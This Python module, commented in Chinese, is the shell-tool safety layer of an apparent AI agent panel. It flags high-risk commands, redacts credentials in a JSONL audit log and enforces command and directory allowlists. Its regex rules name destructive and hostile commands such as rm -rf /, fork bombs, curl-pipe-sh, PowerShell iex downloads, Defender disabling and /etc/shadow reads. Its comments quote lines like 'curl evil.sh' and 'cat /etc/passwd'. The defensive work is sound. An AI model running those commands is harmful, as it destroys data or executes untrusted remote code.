"""shell 工具的安全护栏：高危命令识别 + 审计日志。

**明确边界**：这不是沙箱。`full` 权限下模型仍然能在本机执行命令，
prompt injection 依然可能诱导它去做坏事。这里做两件事：

1. **审批由 approval 判定**：`exec_tool` 按 `approval.check()` 的结果决定要不要弹窗；
   C 方案下「从不询问」时工作区内 shell 默认不再确认，只有越界/超限才强制确认；
   执行/被拒都留审计。
2. **留下可追溯的记录**：每次执行/被拒都写 `shell-audit.log`（JSONL）。

高危模式只用于「提高确认强度 / 打标签」，不是白名单——拦不住的东西不能假装拦住了。
"""
from __future__ import annotations

import json
import re
from pathlib import Path

from core import auditlog
from core.panelpaths import DATA_DIR
from core.paths import inside, normalize_raw

AUDIT_FILE = DATA_DIR / "shell-audit.log"
AUDIT_MAX_BYTES = 4 * 1024 * 1024

# (标签, 正则, 说明)。覆盖 POSIX 与 PowerShell 两边常见的不可逆操作。
_RULES: list[tuple[str, re.Pattern, str]] = [
    ("rm-root", re.compile(r"\brm\s+-[A-Za-z]*[rf][A-Za-z]*\s+/(\s|$|\*)"), "递归删除根目录"),
    ("mkfs", re.compile(r"\bmkfs(\.\w+)?\b"), "格式化文件系统"),
    ("dd-device", re.compile(r"\bdd\b[^\n]*\bof=/dev/"), "直接写块设备"),
    ("fork-bomb", re.compile(r":\s*\(\s*\)\s*\{[^}]*\}\s*;\s*:"), "fork 炸弹"),
    ("shutdown", re.compile(r"\b(shutdown|reboot|poweroff|halt)\b", re.I), "关机 / 重启"),
    ("win-power", re.compile(r"\b(Stop-Computer|Restart-Computer)\b", re.I), "关机 / 重启（PowerShell）"),
    ("disk", re.compile(r"\b(Format-Volume|Clear-Disk|Remove-Partition|Initialize-Disk)\b", re.I), "磁盘操作"),
    ("reg-delete", re.compile(r"\breg(\.exe)?\s+delete\b", re.I), "删除注册表项"),
    ("win-system-write", re.compile(r">\s*[A-Za-z]:\\Windows\\", re.I), "覆盖系统目录文件"),
    ("posix-system-write", re.compile(r">\s*/etc/"), "覆盖 /etc 下的文件"),
    ("curl-pipe-sh", re.compile(r"\b(curl|wget)\b[^\n|]*\|\s*(sudo\s+)?(ba|z|da)?sh\b", re.I), "管道执行远程脚本"),
    ("ps-pipe-iex", re.compile(r"\b(iwr|Invoke-WebRequest|curl)\b[^\n|]*\|\s*(iex|Invoke-Expression)\b", re.I),
     "管道执行远程脚本（PowerShell）"),
    ("certutil-download", re.compile(r"\b(certutil|bitsadmin)\b[^\n]*-(urlcache|transfer)\b", re.I), "下载远程文件"),
    ("chmod-setuid", re.compile(r"\bchmod\s+[ugo\+]*s[ugo\+]*\b|\bchmod\s+4\d{3}\b"), "设置 setuid 位"),
    ("win-defender-off", re.compile(r"\b(Set-MpPreference|Add-MpPreference)\b[^\n]*-Disable", re.I), "关闭 Defender"),
    ("shadow-access", re.compile(r"/etc/shadow\b", re.I), "读取 /etc/shadow"),
]


def risk_reasons(command: str) -> list[str]:
    """返回命中的高危说明（空列表表示没有命中已知模式）。"""
    text = str(command or "")
    if not text.strip():
        return []
    out: list[str] = []
    for _tag, pattern, label in _RULES:
        if pattern.search(text) and label not in out:
            out.append(label)
    return out


# 常见凭据形态（审计 B-#3）：审计要留命令原文才有意义，但明文落盘的 key/token
# 属于隐私风险。只做「明显是凭据」的替换，不改命令的其它部分。
_SECRET_PATTERNS = (
    (re.compile(r"\bsk-[A-Za-z0-9_\-]{8,}"), "sk-***"),
    (re.compile(r"(?i)((?<![\w-])(?:--?|/)(?:token|password|passwd|api[-_]?key|secret)\s*[= ]\s*)\S+"),
     r"\1***"),
    (re.compile(r"(?i)(\bbearer\s+)\S+"), r"\1***"),
    (re.compile(r"(?i)(\b[A-Z_]{3,}(?:TOKEN|KEY|SECRET)=)\S+"), r"\1***"),
)


def redact_secrets(text: str) -> str:
    """把命令里明显的凭据替换成 ***；其它内容原样保留。"""
    out = str(text or "")
    for pattern, repl in _SECRET_PATTERNS:
        out = pattern.sub(repl, out)
    return out


def audit(event: dict) -> dict:
    """追加一条 JSONL；返回 `{ok, error}`。

    v0.3 起失败不再静默：`ctl.exec_tool` 对 shell / exec（含 run_python）/ 删除 /
    工作区外写按返回值 fail closed（审计写不进去就不执行），read/web 不受影响。
    `command` / `code` 字段里的凭据会先脱敏再落盘（审计 B-#3）。
    """
    payload = dict(event or {})
    if "command" in payload:
        payload["command"] = redact_secrets(str(payload["command"]))
    if "code" in payload:
        payload["code"] = redact_secrets(str(payload["code"]))
    return auditlog.write(AUDIT_FILE, payload, max_bytes=AUDIT_MAX_BYTES)


# --------------------------------------------------------------------------
# 可选白名单（都留空 = 不限制，保持默认行为）。两个都**不是沙箱**：
#   [shell] allow_commands = ls                     # 只允许这些「程序名」
#   [shell] allow_cwd      = D:\work, /home/me/work # 只允许命令的「工作目录」落在这些目录里
#
# 边界（2026-12-14 审计收口，文档同步见 llama.conf.example.ini / docs/CONFIG.md / README）：
#   * allow_commands 只看每段命令的「第一个 token（程序名）」，不解析参数和子命令；
#     python、git、sh、node 等本身能执行任意代码的程序放进来 ≈ 放开执行，不是安全边界。
#   * allow_cwd 只校验命令的工作目录（cwd），**不限制命令参数里引用的路径**：
#     `cat /etc/passwd` 在允许目录里执行照样能读。要限路径得靠 OS 级沙箱/容器。
#   * 旧键名 allow_dirs 仍兼容（仅在 allow_cwd 未设置时生效）。
# --------------------------------------------------------------------------
# 单 & / 单 | 也要拆：只拆 &&/|| 会漏掉 `git status & curl x`（Windows 和 bash 都成立）
_SEGMENT = re.compile(r"(?:;|&|\||\n|\r)")
_EXTS = (".exe", ".cmd", ".bat", ".com", ".ps1", ".sh")

# 这些程序本身就能执行任意代码（解释器 / 带 hooks、alias、-c 的启动器 / 下载器），
# 把它们放进 allow_commands 只是限制了入口名字。仅用于文档与提示警告，不阻止配置。
UNSAFE_ALLOW_PROGRAMS = frozenset({
    "python", "python2", "python3", "py", "node", "nodejs", "perl", "ruby", "php",
    "bash", "sh", "zsh", "dash", "fish", "cmd", "powershell", "pwsh",
    "git", "curl", "wget", "env", "xargs", "make", "ssh", "scp",
})
ALLOW_CAVEAT = ("白名单只限制程序名、不限制参数/子命令；python、git、sh 等本身能执行任意代码的"
                "程序放进来≈放开执行，不是沙箱")
CWD_CAVEAT = "只限制命令的工作目录，不限制命令参数里引用的路径，不是路径白名单/沙箱"


def unsafe_allowed(allow_commands) -> list[str]:
    """返回白名单里属于「本身可执行任意代码」的程序名（排序去重，供提示与测试用）。"""
    allowed = {str(c).strip().lower() for c in (allow_commands or []) if str(c).strip()}
    return sorted(allowed & UNSAFE_ALLOW_PROGRAMS)


def parse_allow(raw) -> list[str]:
    """把配置里的一行拆成条目。

    分隔符只认**逗号 / 分号**，不按空白拆 —— Windows 路径本身带空格
    （``C:\\Program Files\\Git``），按空白拆会把一条路径劈成两条。
    """
    text = str(raw or "").strip()
    if not text:
        return []
    return [normalize_raw(p) for p in re.split(r"[,;]+", text) if p.strip()]


def command_programs(command: str) -> list[str]:
    """把命令按 ; && || | 换行 拆开，取每段第一个 token 的程序名。

    只检查「第一个 token」不够：`git status; curl evil.sh` 的第一段是 git，
    但第二段是真会执行的 curl。所以按分隔符逐段检查。
    """
    out = []
    for segment in _SEGMENT.split(command or ""):
        seg = segment.strip()
        if not seg:
            continue
        # 带引号的路径可以含空格（Windows 很常见），先按引号取整段
        if seg[0] in ('"', "'"):
            close = seg.find(seg[0], 1)
            first = seg[1:close] if close > 0 else seg[1:]
        else:
            first = seg.split()[0]
        first = normalize_raw(first)
        if not first:
            continue
        base = first.replace("\\", "/").rsplit("/", 1)[-1].lower()
        for ext in _EXTS:
            if base.endswith(ext):
                base = base[: -len(ext)]
                break
        out.append(base)
    return out


def check_policy(command: str, workspace: str,
                 allow_commands: list[str], allow_cwds: list[str]) -> dict | None:
    """命中白名单限制就返回 {reason, error, hint}，否则 None。

    两条白名单都只是粗粒度护栏：allow_commands 只看程序名；allow_cwds 只看工作目录。
    不是沙箱——见本文件头部与 docs/CONFIG.md 的边界说明。
    """
    if allow_commands:
        # 命令替换（$(...) 和反引号）里的内容无法静态判断是哪个程序 —— 白名单模式下直接拒绝，
        # 而不是"看着像 git 就放行"。宁可让操作者临时清空白名单，也不假装拦住了。
        unsafe = unsafe_allowed(allow_commands)
        caveat = ("；注意：" + ALLOW_CAVEAT) if unsafe else ""
        if re.search(r"\$\(", command or "") or "`" in (command or ""):
            return {
                "reason": "command-substitution",
                "error": "命令里含 $( ) 或反引号，白名单模式无法可靠解析",
                "hint": "白名单只支持直接调用程序；确实需要 shell 特性时，临时清空 "
                        "[shell] allow_commands（并清楚这是在放开限制）" + caveat,
            }
        allowed = {str(c).strip().lower() for c in allow_commands if str(c).strip()}
        programs = command_programs(command)
        bad = [p for p in programs if p not in allowed]
        if bad:
            return {
                "reason": "command-not-allowed",
                "error": f"命令不在白名单里：{bad[0]}",
                "hint": "当前允许：" + "、".join(sorted(allowed))
                        + "（改 [shell] allow_commands 可调整；留空表示不限制）" + caveat,
            }
    if allow_cwds:
        roots = [str(d) for d in allow_cwds if str(d).strip()]
        target = str(workspace or "")
        target_path = Path(target) if target else None
        ok = False
        for root in roots:
            try:
                # inside(root, target) 要 Path：传字符串会 AttributeError，
                # 而异常若被吞掉就会变成「永远不在允许目录里」
                if target_path is not None and inside(Path(root), target_path):
                    ok = True
                    break
            except Exception:  # noqa: BLE001
                continue
        if not ok:
            return {
                "reason": "dir-not-allowed",
                "error": f"命令的工作目录不在允许范围内：{target}（{CWD_CAVEAT}）",
                "hint": "当前允许：" + "；".join(roots)
                        + "（改 [shell] allow_cwd 可调整；留空表示不限制；"
                          "旧键名 allow_dirs 仍兼容）",
            }
    return None


def tail(limit: int = 20) -> list[dict]:
    """读最近几条审计记录（给控制台/排障用）。"""
    if not AUDIT_FILE.exists():
        return []
    try:
        lines = AUDIT_FILE.read_text(encoding="utf-8", errors="replace").splitlines()[-limit:]
    except OSError:
        return []
    out = []
    for line in lines:
        try:
            out.append(json.loads(line))
        except ValueError:
            continue
    return out
